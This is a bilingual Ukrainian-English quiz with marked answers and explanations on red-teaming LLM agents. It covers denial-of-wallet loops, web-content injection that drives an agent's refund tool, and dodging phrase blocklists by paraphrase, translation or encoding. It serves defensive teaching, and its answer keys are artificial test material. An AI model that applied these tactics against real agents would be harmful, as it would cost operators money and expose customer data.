uk: Атакувальник змушує агента без кінця викликати tools і спалювати бюджет. До якої категорії OWASP Top 10 for LLM 2025 це належить?
en: An attacker makes an agent call tools endlessly and burn the budget. Which OWASP Top 10 for LLM 2025 category does this belong to?

- [ ] LLM09 Misinformation
- [ ] LLM04 Data and Model Poisoning
- [x] LLM10 Unbounded Consumption
- [ ] LLM03 Supply Chain

why.uk: Unbounded Consumption (LLM10) охоплює надмірне споживання ресурсів: denial of service, «denial of wallet» і нескінченні цикли агентів. Захист — ліміти кроків, токенів, вартості й часу на run і на користувача, які застосовує код.
why.en: Unbounded Consumption (LLM10) covers excessive resource use: denial of service, "denial of wallet" and endless agent loops. The defence is limits on steps, tokens, cost and time per run and per user, enforced by code.

### Quiz: advanced

#### 1

uk: Новий захист від injection показав ASR 1% на відомому статичному бенчмарку. Чому цього мало для висновку про стійкість?
en: A new injection defence showed 1% ASR on a well-known static benchmark. Why is this not enough to conclude it is robust?

- [ ] uk: Бо статичні бенчмарки завжди завищують ASR через шум
  en: Because static benchmarks always overstate ASR because of noise
- [ ] uk: Бо 1% статистично не відрізняється від 0% на будь-якому наборі
  en: Because 1% is statistically indistinguishable from 0% on any set
- [ ] uk: Бо бенчмарки придатні лише для jailbreaks, а не для injection
  en: Because benchmarks are only suitable for jailbreaks, not injection
- [x] uk: Бо атакувальник адаптується, тож потрібні адаптивні атаки
  en: Because attackers adapt, so adaptive attacks are needed

why.uk: Статичні payloads не знають про захист, а справжній атакувальник оптимізує атаку саме під нього. Тому захисти оцінюють адаптивними атаками (оптимізація, автоматичні атакувальники, людські спроби), і такі оцінки зазвичай дають набагато вищий ASR.
why.en: Static payloads know nothing about the defence, while a real attacker optimises the attack against it. That is why defences are evaluated with adaptive attacks (optimisation, automated attackers, human attempts), and such evaluations usually yield a much higher ASR.

#### 2

uk: Атака на витяг даних іншого клієнта спрацювала 1 раз з 10 спроб. Як це класифікувати?
en: An attack to extract another customer's data succeeded once in 10 attempts. How should this be classified?

- [ ] uk: Як шум: результат не відтворюється стабільно, тож це не знахідка
  en: As noise: the result does not reproduce reliably, so it is not a finding
- [x] uk: Як підтверджену вразливість: атакувальник просто повторить спробу
  en: As a confirmed vulnerability: an attacker will simply retry
- [ ] uk: Як низький ризик, бо 10% нижче типового порогу ASR для релізу
  en: As low risk, because 10% is below the typical ASR threshold for a release
- [ ] uk: Як помилку judge, бо модель із `temperature` > 0 поводиться випадково
  en: As a judge error, because a model with `temperature` > 0 behaves randomly

why.uk: Для атакувальника важить, чи вдасться хоч раз, а повтор майже нічого не коштує. Тому для ймовірнісних систем ASR рахують за кількома спробами, а серйозність визначає шкода, а не частота успіху.
why.en: What matters to an attacker is whether it works at least once, and retrying costs almost nothing. So for probabilistic systems ASR is measured over several attempts, and severity is set by the harm rather than the success rate.

#### 3

uk: Бюджет red teaming обмежений, а застосунок — агент з tool `issue_refund`, що читає публічні вебсторінки. На чому зосередитися?
en: The red-teaming budget is limited, and the application is an agent with an `issue_refund` tool that reads public web pages. What should the focus be?

- [x] uk: На шляхах, де недовірений вміст може запустити дію з наслідками
  en: On the paths where untrusted content can trigger a consequential action
- [ ] uk: На загальних jailbreaks базової моделі з великих публічних збірок атак
  en: On generic jailbreaks of the base model from large public attack collections
- [ ] uk: На токсичності відповідей у розмовах без використання tools
  en: On toxicity of replies in conversations that use no tools
- [ ] uk: На стійкості моделі до помилок і опечаток у запитах
  en: On the model's robustness to errors and typos in requests

why.uk: Пріоритети задає threat model: найбільша шкода тут — гроші, а шлях до неї проходить через вебвміст, який контролює будь-хто. Загальні jailbreaks і токсичність важливі менше, ніж конкретний сценарій, що веде до незворотної дії.
why.en: Priorities come from the threat model: the greatest harm here is money, and the path to it runs through web content anyone can control. Generic jailbreaks and toxicity matter less than the specific scenario that leads to an irreversible action.

#### 4

uk: Знайдений jailbreak «виправили», додавши його фразу в blocklist, і повторний тест пройшов. Що не так з такою перевіркою?
en: A found jailbreak was "fixed" by adding its phrase to a blocklist, and the retest passed. What is wrong with this verification?

- [ ] uk: Нічого: якщо повторний тест пройшов, вразливість закрита
  en: Nothing: if the retest passed, the vulnerability is closed
- [ ] uk: Повторний тест треба було запустити на іншій моделі
  en: The retest should have been run on a different model
- [x] uk: Виправлення підігнане під payload: перевіряти мутації й причину
  en: The fix is fitted to the payload: test mutations and the root cause
- [ ] uk: Blocklist треба застосовувати до відповідей, а не до запитів
  en: The blocklist must be applied to the replies, not to the requests

why.uk: Перефразування, переклад чи кодування тієї самої атаки оминають blocklist. Справжня перевірка — мутації знахідки (converters у PyRIT, strategies у promptfoo) і усунення причини: прав, потоків даних чи відсутньої перевірки.
why.en: A paraphrase, translation or encoding of the same attack bypasses a blocklist. A real verification uses mutations of the finding (converters in PyRIT, strategies in promptfoo) and fixes the root cause: permissions, data flows or a missing check.
